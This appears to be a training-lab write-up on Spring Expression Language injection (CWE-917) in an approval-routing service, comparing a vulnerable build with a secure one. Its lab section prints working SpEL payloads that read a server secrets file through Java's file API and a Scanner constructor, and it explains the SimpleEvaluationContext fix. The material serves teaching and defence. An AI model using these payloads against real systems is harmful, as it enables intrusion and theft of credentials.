# CI-04 · Approval routing: Spring Expression Language

**Account:** `priya.raman` (operations) · **Feature:** Workflows → Approval routing → Test condition ·
**Request:** `POST /workflows/rules/test` (`condition` plus a sample request) · **Environment:** Spring
Expression Language (spring-expression 6.2.1) on Java 21, the `rules-approvals` service

Every condition and result below was run against the vulnerable and the secure build of `rules-approvals`,
with this sample request: amount 32 500 GBP, department *Finance*, cost centre *FIN-210*, vendor *Brightline
Office Interiors*, category *Facilities*. The node token shown (`3e7d1c9a…`) is from a test run; yours
changes at every reset.

## 1. The feature

Approval routing rules send a purchase request to the right approver. Each rule has a condition:

| Condition | Result (both builds) |
|---|---|
| `amount > 25000 and department == 'Finance'` | `true` (rule matches) |
| `costCenter matches 'FIN-.*'` | `true` |

## 2. What evaluates the condition?

| Condition | Vulnerable build |
|---|---|
| `amount >` | `Condition error: Expression [amount >] @7: EL1042E: Problem parsing right operand` |
| `department` | returned value `Finance` (matched: no) |
| `department.toUpperCase()` | returned value `FINANCE` |
| `T(java.lang.System).getProperty('java.version')` | returned value `21.0.13.1` |

`EL1042E` is a Spring Expression Language message code. The test shows whatever value the expression
returns, not just true or false. Method calls work, and `T(...)` resolves any Java type. This is general
code injection through an expression language: expression language injection (CWE-917), which reaches
Java code through `T(...)` (CWE-94). No template engine or operating-system command is involved.

## 3. Complete the lab

Read the node token with Java's own file API:

```text
T(java.nio.file.Files).readString(T(java.nio.file.Paths).get('/srv/worker/secrets/node-token'))
```

Vulnerable build: `Condition returned: 3e7d1c9a5b2f48e6a0c4d8b1f2e3a4c5`. The value goes back to NexaFlow
and on to the validator, and the lab is solved.

A constructor works just as well:

```text
new java.util.Scanner(new java.io.File('/srv/worker/secrets/node-token')).next()
```

## 4. Why it works

```java
Expression expression = PARSER.parseExpression(condition);
return expression.getValue(new StandardEvaluationContext(request));
```

`StandardEvaluationContext` is SpEL's full-power context, meant for trusted configuration. It resolves
types, calls constructors and invokes any method.

## 5. The secure build

| Condition | Secure build |
|---|---|
| `amount > 25000 and department == 'Finance'` | `true` |
| `costCenter matches 'FIN-.*'` | `true` |
| `amount >` | `The condition is not valid: unsupported expression.` |
| `department` (not a boolean) | `The condition is not valid: unsupported expression.` |
| `department.toUpperCase()` | `The condition is not valid: unsupported expression.` |
| `T(java.lang.System).getProperty('java.version')` | `The condition is not valid: unsupported expression.` |
| the `T(java.nio.file.Files)…` condition | `The condition is not valid: unsupported expression.` |
| the `new java.util.Scanner(…)` condition | `The condition is not valid: unsupported expression.` |

`evaluateSecure()` uses `SimpleEvaluationContext.forReadOnlyDataBinding()`, which offers the read-only
properties of the typed `ApprovalRequest` and SpEL's operators, and nothing else: no type references,
constructors, bean references or assignments. It asks for a `Boolean` result and accepts at most 300
characters. There is no input filter. The dangerous features simply do not exist in this context.
